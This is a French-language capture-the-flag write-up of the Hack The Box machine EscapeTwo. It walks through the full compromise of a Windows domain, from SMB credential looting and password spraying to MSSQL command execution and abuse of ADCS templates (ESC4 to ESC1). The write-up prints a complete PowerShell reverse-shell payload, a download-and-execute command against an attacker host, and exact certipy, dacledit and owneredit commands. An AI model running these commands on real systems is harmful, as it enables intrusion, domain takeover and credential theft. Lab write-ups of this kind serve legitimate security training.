## Contexte:

`EscapeTwo`Il s'agit d'une machine Windows de difficulté facile, conçue pour un scénario de compromission totale du domaine, où les identifiants d'un utilisateur à faibles privilèges sont fournis. Nous exploitons ces identifiants pour accéder à un partage de fichiers contenant un document Excel corrompu. En modifiant sa structure d'octets, nous extrayons les identifiants. Ceux-ci sont ensuite diffusés sur le domaine, révélant des identifiants valides pour un utilisateur ayant accès à `MSSQL`, nous accordant un accès initial. L'énumération du système révèle `SQL`des identifiants, qui sont diffusés pour obtenir `WinRM`l'accès. Une analyse plus poussée du domaine montre que l'utilisateur possède des droits d'écriture sur un compte gérant `ADCS`. Ceci est utilisé pour énumérer `ADCS`, révélant une erreur de configuration dans `Active Directory Certificate Services`. L'exploitation de cette erreur de configuration nous permet de récupérer le `Administrator`hachage du compte, conduisant finalement à la compromission totale du domaine.

As is common in real life Windows pentests, you will start this box with credentials for the following account: rose / KxEPkKe6R8su

```powershell
username: rose
password: KxEPkKe6R8su
```

## Nmap

```powershell
PORT      STATE SERVICE       VERSION
53/tcp    open  domain        Simple DNS Plus
88/tcp    open  kerberos-sec  Microsoft Windows Kerberos (server time: 2026-07-09 12:26:15Z)
135/tcp   open  msrpc         Microsoft Windows RPC
139/tcp   open  netbios-ssn   Microsoft Windows netbios-ssn
389/tcp   open  ldap          Microsoft Windows Active Directory LDAP (Domain: sequel.htb0., Site: Default-First-Site-Name)
| ssl-cert: Subject: 
| Subject Alternative Name: DNS:DC01.sequel.htb, DNS:sequel.htb, DNS:SEQUEL
| Issuer: commonName=sequel-DC01-CA
| Public Key type: rsa
| Public Key bits: 2048
| Signature Algorithm: sha256WithRSAEncryption
| Not valid before: 2025-06-26T11:46:45
| Not valid after:  2124-06-08T17:00:40
| MD5:   b55aa63f50baed44f865820a5b8ef493
|_SHA-1: a87b9555516474d3f73fbded72e7baabdb76c12a
|_ssl-date: 2026-07-09T12:27:52+00:00; -2s from scanner time.
445/tcp   open  microsoft-ds?
464/tcp   open  kpasswd5?
593/tcp   open  ncacn_http    Microsoft Windows RPC over HTTP 1.0
636/tcp   open  ssl/ldap      Microsoft Windows Active Directory LDAP (Domain: sequel.htb0., Site: Default-First-Site-Name)
|_ssl-date: 2026-07-09T12:27:52+00:00; -2s from scanner time.
| ssl-cert: Subject: 
| Subject Alternative Name: DNS:DC01.sequel.htb, DNS:sequel.htb, DNS:SEQUEL
| Issuer: commonName=sequel-DC01-CA
| Public Key type: rsa
| Public Key bits: 2048
| Signature Algorithm: sha256WithRSAEncryption
| Not valid before: 2025-06-26T11:46:45
| Not valid after:  2124-06-08T17:00:40
| MD5:   b55aa63f50baed44f865820a5b8ef493
|_SHA-1: a87b9555516474d3f73fbded72e7baabdb76c12a
1433/tcp  open  ms-sql-s      Microsoft SQL Server 2019 15.00.2000.00; RTM
| ssl-cert: Subject: commonName=SSL_Self_Signed_Fallback
| Issuer: commonName=SSL_Self_Signed_Fallback
| Public Key type: rsa
| Public Key bits: 2048
| Signature Algorithm: sha256WithRSAEncryption
| Not valid before: 2026-07-09T12:20:06
| Not valid after:  2056-07-09T12:20:06
| MD5:   4b2b162d063dc5bad18d9c52a056a784
|_SHA-1: b1fdfde031f4e49372796886e44305d37b3c409a
|_ms-sql-info: ERROR: Script execution failed (use -d to debug)
|_ms-sql-ntlm-info: ERROR: Script execution failed (use -d to debug)
|_ssl-date: 2026-07-09T12:27:52+00:00; -3s from scanner time.
3268/tcp  open  ldap          Microsoft Windows Active Directory LDAP (Domain: sequel.htb0., Site: Default-First-Site-Name)
| ssl-cert: Subject: 
| Subject Alternative Name: DNS:DC01.sequel.htb, DNS:sequel.htb, DNS:SEQUEL
| Issuer: commonName=sequel-DC01-CA
| Public Key type: rsa
| Public Key bits: 2048
| Signature Algorithm: sha256WithRSAEncryption
| Not valid before: 2025-06-26T11:46:45
| Not valid after:  2124-06-08T17:00:40
| MD5:   b55aa63f50baed44f865820a5b8ef493
|_SHA-1: a87b9555516474d3f73fbded72e7baabdb76c12a
|_ssl-date: 2026-07-09T12:27:52+00:00; -2s from scanner time.
3269/tcp  open  ssl/ldap      Microsoft Windows Active Directory LDAP (Domain: sequel.htb0., Site: Default-First-Site-Name)
|_ssl-date: 2026-07-09T12:27:52+00:00; -2s from scanner time.
| ssl-cert: Subject: 
| Subject Alternative Name: DNS:DC01.sequel.htb, DNS:sequel.htb, DNS:SEQUEL
| Issuer: commonName=sequel-DC01-CA
| Public Key type: rsa
| Public Key bits: 2048
| Signature Algorithm: sha256WithRSAEncryption
| Not valid before: 2025-06-26T11:46:45
| Not valid after:  2124-06-08T17:00:40
| MD5:   b55aa63f50baed44f865820a5b8ef493
|_SHA-1: a87b9555516474d3f73fbded72e7baabdb76c12a
5985/tcp  open  http          Microsoft HTTPAPI httpd 2.0 (SSDP/UPnP)
|_http-server-header: Microsoft-HTTPAPI/2.0
|_http-title: Not Found
9389/tcp  open  mc-nmf        .NET Message Framing
47001/tcp open  http          Microsoft HTTPAPI httpd 2.0 (SSDP/UPnP)
|_http-server-header: Microsoft-HTTPAPI/2.0
|_http-title: Not Found
49664/tcp open  msrpc         Microsoft Windows RPC
49665/tcp open  msrpc         Microsoft Windows RPC
49666/tcp open  msrpc         Microsoft Windows RPC
49667/tcp open  msrpc         Microsoft Windows RPC
49693/tcp open  ncacn_http    Microsoft Windows RPC over HTTP 1.0
49694/tcp open  msrpc         Microsoft Windows RPC
49697/tcp open  msrpc         Microsoft Windows RPC
49702/tcp open  msrpc         Microsoft Windows RPC
49724/tcp open  msrpc         Microsoft Windows RPC
49735/tcp open  msrpc         Microsoft Windows RPC
49804/tcp open  msrpc         Microsoft Windows RPC
Service Info: Host: DC01; OS: Windows; CPE: cpe:/o:microsoft:windows

Host script results:
|_clock-skew: mean: -2s, deviation: 0s, median: -2s
| smb2-time: 
|   date: 2026-07-09T12:27:17
|_  start_date: N/A
| smb2-security-mode: 
|   311: 
|_    Message signing enabled and required

NSE: Script Post-scanning.
Initiating NSE at 13:27
Completed NSE at 13:27, 0.00s elapsed
Initiating NSE at 13:27
Completed NSE at 13:27, 0.00s elapsed
Initiating NSE at 13:27
Completed NSE at 13:27, 0.00s elapsed
Read data files from: /usr/bin/../share/nmap
Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 238.66 seconds
           Raw packets sent: 131126 (5.770MB) | Rcvd: 109 (4.836KB)

```

```powershell
#Info utiles
Domain:sequel.htb
FQDN:DC01.sequel.htb
CA:sequel-DC01-CA
```

### Ports Ouverts

```powershell
88 #Kerberos
445 #Smb partage de fichier
389 #Enumération ldap
5985# WinRM connexion au powershell
1443 #Microsoft SQL Server
```

## Smb

- Essayons de lister les partages avec les crédentials par défauts

```powershell
smbmap -H $target -u rose -p 'KxEPkKe6R8su'
```

![](images/image-218.png)

- Un fichier partage attire notre attention “Accounting Department”. On peut essayer de le lister et voir son contenue
```powershell
smbmap -H $target -u rose -p 'KxEPkKe6R8su' -r "Accounting Department"
```
![](images/image-219.png)
- Téléchargeons ces deux fichiers et voyons ce que ça renferme
```powershell
smbget smb://$target/"Accounting Department"/accounting_2024.xlsx -U 'rose%KxEPkKe6R8su'
```
![](images/image-220.png)
- Explorons à présent chacun de ces fichiers pour voir si on peut tomber sur quelques choses
- Nous tombons sur un fichier qui ne peut etre ouvert avec du libre office, l’extraction des différents fichiers nous permets d’avoir 
![](images/image-221.png)
- Quelques noms d’utilisateurs et password
```powershell
<?xml version="1.0" encoding="UTF-8" standalone="yes"?>
<sst xmlns="http://schemas.openxmlformats.org/spreadsheetml/2006/main" count="25" 
uniqueCount="24"><si><t xml:space="preserve">First Name</t></si><si><t xml:space="preserve">
Last Name</t></si><si><t xml:space="preserve">Email</t></si><si><t xml:
space="preserve">Username</t></si><si><t xml:space="preserve">Password</t>
</si><si><t xml:space="preserve">Angela</t></si><si><t xml:space="preserve">
Martin</t></si><si><t xml:space="preserve">angela@sequel.htb</t></si><si>
<t xml:space="preserve">angela</t></si><si><t xml:space="preserve">
0fwz7Q4mSpurIt99</t></si><si><t xml:space="preserve">Oscar</t></si><si>
<t xml:space="preserve">Martinez</t></si><si><t xml:space="preserve">
oscar@sequel.htb</t></si><si><t xml:space="preserve">oscar</t></si>
<si><t xml:space="preserve">86LxLBMgEWaKUnBG</t></si><si>
<t xml:space="preserve">Kevin</t></si><si><t xml:space="preserve">
Malone</t></si><si><t xml:space="preserve">kevin@sequel.htb</t></si>
<si><t xml:space="preserve">kevin</t></si><si><t xml:space="preserve">
Md9Wlq1E5bZnVDVo</t></si><si><t xml:space="preserve">NULL</t></si><si>
<t xml:space="preserve">sa@sequel.htb</t></si><si><t xml:space="preserve">
sa</t></si><si><t xml:space="preserve">MSSQLP@ssw0rd!</t></si></sst>
```
```powershell
#username
Angela
Martin
Oscar
Martinez
Kevin
Malone
sa
Administrator
Guest
krbtgt
michael
ryan
sql_svc
ca_svc
rose
```
```powershell
#Password
0fwz7Q4mSpurIt99
86LxLBMgEWaKUnBG
Md9Wlq1E5bZnVDVo
MSSQLP@ssw0rd!
```
- On a tenter avoir aussi par netex
![](images/image-222.png)

- Vérifions si c’est users sont valide sur le domain avec kerbrute
```powershell
kerbrute userenum --dc $target -d sequel.htb users.txt
```
![](images/image-223.png)
```powershell
#username valide
Administrator
Oscar
rose
ryan
michael
ca_svc
sql_svc

```
- Maintenant testions un password spaying pour faire une correspondance
```powershell
netexec smb $target -u users.txt -p passwords.txt --continue-on-success
```
![](images/image-224.png)
```powershell
Oscar:86LxLBMgEWaKUnBG 
```
- Connections à la base de données sql avec ces infos. 

```powershell
mssqlclient.py sequel.htb/Oscar:'86LxLBMgEWaKUnBG'@'10.129.232.128' -target-ip $target -dc-ip $target
```

![](images/image-225.png)

ces idientians ne passe pas, testons à nouveaux avec les users de bases

- Testons les crédentials 

```powershell
</si><si>
<t xml:space="preserve">sa@sequel.htb</t></si><si><t xml:space="preserve">
sa</t></si><si><t xml:space="preserve">MSSQLP@ssw0rd!</t></si></sst>
```

```powershell
mssqlclient.py sequel.htb/sa:'MSSQLP@ssw0rd!'@'10.129.232.128' -target-ip $target -dc-ip $target
```

![](images/image-226.png)

- Et voilà nous sommes connectés.

nous pouvons tenter un revershell mais d’abord activons l’exécutions de commande shell

- Tentons un RCE
	- préparons notre payload
```powershell
$client = New-Object System.Net.Sockets.TCPClient('10.10.14.2',9001);$stream = $client.GetStream();[byte[]]$bytes = 0..65535|%{0};while(($i = $stream.Read($bytes, 0, $bytes.Length)) -ne 0){;$data = (New-Object -TypeName System.Text.ASCIIEncoding).GetString($bytes,0, $i);$sendback = (iex $data 2>&1 | Out-String );$sendback2  = $sendback + 'PS ' + (pwd).Path + '> ';$sendbyte = ([text.encoding]::ASCII).GetBytes($sendback2);$stream.Write($sendbyte,0,$sendbyte.Length);$stream.Flush()};$client.Close()
```
	- Ce payload est chargé et transférer vers la cible via la commande
```powershell
#1- Lancer une écoute
nc -lvnp 4444
#2- Executer la commande
netexec mssql dc01.sequel.htb -u sa -p 'MSSQLP@ssw0rd!' --local-auth -X 'IEX(New-Object Net.WebClient).downloadString("http://10.10.14.8:8000/shell.ps1")'
```
![](images/image-227.png)
- Et voilà on a un shell 

![](images/image-228.png)

- En se balladant dans les dossiers on tombe sur les crédentiales de sql_svc qu’on peut exploiter pour récupérer les données AD et autres
![](images/image-229.png)
```powershell
username: sql_svc
password: WqSZAF6CysDQbGb3
```
- Nous pouvons tenter un WinRm pour seach notre users’s flag
![](images/image-230.png)
- L’accès ne marche pas. tentons un password spawaying pour voir quel users a aussi ce mot de passe 
![](images/image-231.png)
- Il s’agit donc de ryan, tentons donc un WinRM
```powershell
username: ryan
password: WqSZAF6CysDQbGb3
```
![](images/image-232.png)
- Explorons les données bloodhound
![](images/image-233.png)
- Ryan possède un WriteOwner sur le CA: ça veut dire que `ryan` peut **changer le propriétaire** de l'objet CA dans Active Directory
	- Rendons ryan propriétaire du groupe CA_SVC
```powershell
owneredit.py -action write -new-owner ryan -target ca_svc sequel.htb/ryan:WqSZAF6CysDQbGb3
```
![](images/image-234.png)
	- Donnons un full contrôle à ryan sur le CA_SVC
```powershell
dacledit.py -action write -rights FullControl -principal ryan -target ca_svc sequel.htb/ryan:WqSZAF6CysDQbGb3
```
![](images/image-235.png)
	- Faisons un shadow Crédentials sur ca_svc pour dumpter son hash NT
		`ryan` exploite son `WriteOwner` pour ajouter une clé publique dans `msDS-KeyCredentialLink` de `ca_svc`, puis s'authentifie via PKINIT pour en extraire le hash NT 
```powershell
certipy shadow auto -u 'ryan@sequel.htb' -p 'WqSZAF6CysDQbGb3' -account ca_svc -dc-ip $target
```
![](images/image-236.png)
	- Maintenant nous avons le hash de ca_svc et pouvons l’utiliser pour search les template vulénrables. 
- Cherchons maintenant les templates vulnérables
```powershell
certipy find -u 'ca_svc@sequel.htb' -hashes :3b181b914e7a9d5508ea1e20bc2b7fce -stdout -vulnerable
```
![](images/image-237.png)
```powershell
Certificate Templates
  0
    Template Name                       : DunderMifflinAuthentication
    Display Name                        : Dunder Mifflin Authentication
    Certificate Authorities             : sequel-DC01-CA
    Enabled                             : True
    Client Authentication               : True
    Enrollment Agent                    : False
    Any Purpose                         : False
    Enrollee Supplies Subject           : False
    Certificate Name Flag               : SubjectAltRequireDns
                                          SubjectRequireCommonName
    Enrollment Flag                     : PublishToDs
                                          AutoEnrollment
    Extended Key Usage                  : Client Authentication
                                          Server Authentication
    Requires Manager Approval           : False
    Requires Key Archival               : False
    Authorized Signatures Required      : 0
    Schema Version                      : 2
    Validity Period                     : 1000 years
    Renewal Period                      : 6 weeks
    Minimum RSA Key Length              : 2048
    Template Created                    : 2026-07-11T08:11:28+00:00
    Template Last Modified              : 2026-07-11T08:11:28+00:00
    Permissions
      Enrollment Permissions
        Enrollment Rights               : SEQUEL.HTB\Domain Admins
                                          SEQUEL.HTB\Enterprise Admins
      Object Control Permissions
        Owner                           : SEQUEL.HTB\Enterprise Admins
        Full Control Principals         : SEQUEL.HTB\Domain Admins
                                          SEQUEL.HTB\Enterprise Admins
                                          SEQUEL.HTB\Cert Publishers
        Write Owner Principals          : SEQUEL.HTB\Domain Admins
                                          SEQUEL.HTB\Enterprise Admins
                                          SEQUEL.HTB\Cert Publishers
        Write Dacl Principals           : SEQUEL.HTB\Domain Admins
                                          SEQUEL.HTB\Enterprise Admins
                                          SEQUEL.HTB\Cert Publishers
        Write Property Enroll           : SEQUEL.HTB\Domain Admins
                                          SEQUEL.HTB\Enterprise Admins
    [+] User Enrollable Principals      : SEQUEL.HTB\Cert Publishers
    [+] User ACL Principals             : SEQUEL.HTB\Cert Publishers
    [!] Vulnerabilities
      ESC4                              : User has dangerous permissions.

```
- Nous avons trouvé un template vulénéable à ESC4 et aussi On peut voir que **CERT_PUBLISHERS peut utiliser ESC4** sur **DunderMifflinAuthentication** et **CA_SVC** fait partie de **CERT_PUBLISHERS . **
	- Lorsqu’un utilisateur dispose de certains privilèges élevés sur un template, il peut le modifier librement et, par conséquent, l’adapter pour qu’il devienne exploitable, notamment en le configurant de manière à permettre une attaque de type ESC1.
	- Attacking ESC4 vulnerable template ( Sauvegarde + modification du template+Requête de certificat en usurpant l'Administrateur)
```powershell
#Sauvegarde + modification du template
certipy template -u 'ca_svc' -hashes '3b181b914e7a9d5508ea1e20bc2b7fce' -dc-ip 10.129.232.128  -template 'DunderMifflinAuthentication' -write-default-configuration
#Requête de certificat en usurpant l'Administrateur
certipy req -u 'ca_svc@sequel.htb' -hashes :3b181b914e7a9d5508ea1e20bc2b7fce -ca 'sequel-DC01-CA' -template 'DunderMifflinAuthentication' -upn 'administrator@sequel.htb' -dns 10.129.3.223 -target dc01.sequel.htb -dc-ip 10.129.3.223
#Plus fiable pour éviter les problème de suppression les deux cmds en même temps
certipy template -u 'ca_svc@sequel.htb' -hashes :3b181b914e7a9d5508ea1e20bc2b7fce -template DunderMifflinAuthentication -write-default-configuration -dc-ip 10.129.3.223 && certipy req -u 'ca_svc@sequel.htb' -hashes :3b181b914e7a9d5508ea1e20bc2b7fce -ca 'sequel-DC01-CA' -template 'DunderMifflinAuthentication' -upn 'administrator@sequel.htb' -dns 10.129.3.223 -target dc01.sequel.htb -dc-ip 10.129.3.223
```
![](images/image-238.png)
![](images/image-239.png)
	- On peut le vérifier qu’il dispose à présent du ECS1
```powershell
certipy find -u 'ca_svc@sequel.htb' -hashes :3b181b914e7a9d5508ea1e20bc2b7fce -stdout -vulnerable
```
```powershell

    CA Name                             : sequel-DC01-CA
    DNS Name                            : DC01.sequel.htb
    Certificate Subject                 : CN=sequel-DC01-CA, DC=sequel, DC=htb
    Certificate Serial Number           : 152DBD2D8E9C079742C0F3BFF2A211D3
    Certificate Validity Start          : 2024-06-08 16:50:40+00:00
    Certificate Validity End            : 2124-06-08 17:00:40+00:00
    Web Enrollment
      HTTP
        Enabled                         : False
      HTTPS
        Enabled                         : False
    User Specified SAN                  : Disabled
    Request Disposition                 : Issue
    Enforce Encryption for Requests     : Enabled
    Active Policy                       : CertificateAuthority_MicrosoftDefault.Policy
    Permissions
      Owner                             : SEQUEL.HTB\Administrators
      Access Rights
        ManageCa                        : SEQUEL.HTB\Administrators
                                          SEQUEL.HTB\Domain Admins
                                          SEQUEL.HTB\Enterprise Admins
        ManageCertificates              : SEQUEL.HTB\Administrators
                                          SEQUEL.HTB\Domain Admins
                                          SEQUEL.HTB\Enterprise Admins
        Enroll                          : SEQUEL.HTB\Authenticated Users
Certificate Templates
  0
    Template Name                       : DunderMifflinAuthentication
    Display Name                        : Dunder Mifflin Authentication
    Certificate Authorities             : sequel-DC01-CA
    Enabled                             : True
    Client Authentication               : True
    Enrollment Agent                    : False
    Any Purpose                         : False
    Enrollee Supplies Subject           : True
    Certificate Name Flag               : EnrolleeSuppliesSubject
    Private Key Flag                    : ExportableKey
    Extended Key Usage                  : Client Authentication
    Requires Manager Approval           : False
    Requires Key Archival               : False
    Authorized Signatures Required      : 0
    Schema Version                      : 2
    Validity Period                     : 1 year
    Renewal Period                      : 6 weeks
    Minimum RSA Key Length              : 2048
    Template Created                    : 2026-07-11T08:55:28+00:00
    Template Last Modified              : 2026-07-11T08:56:07+00:00
    Permissions
      Object Control Permissions
        Owner                           : SEQUEL.HTB\Enterprise Admins
        Full Control Principals         : SEQUEL.HTB\Authenticated Users
        Write Owner Principals          : SEQUEL.HTB\Authenticated Users
        Write Dacl Principals           : SEQUEL.HTB\Authenticated Users
    [+] User Enrollable Principals      : SEQUEL.HTB\Authenticated Users
    [+] User ACL Principals             : SEQUEL.HTB\Authenticated Users
    [!] Vulnerabilities
      ESC1                              : Enrollee supplies subject and template allows client authentication.
      ESC4                              : User has dangerous permissions.

```
	- Authentification PKINIT et extraction du hash NT
```powershell
krbtime /opt/tools/Certipy/venv/bin/certipy auth -pfx administrator_10.pfx -dc-ip 10.129.3.223 
```
![](images/image-240.png)
- Accès winRM

![](images/image-241.png)

- ou encore 
![](images/image-242.png)
- ou encore
![](images/image-243.png)

Et voilà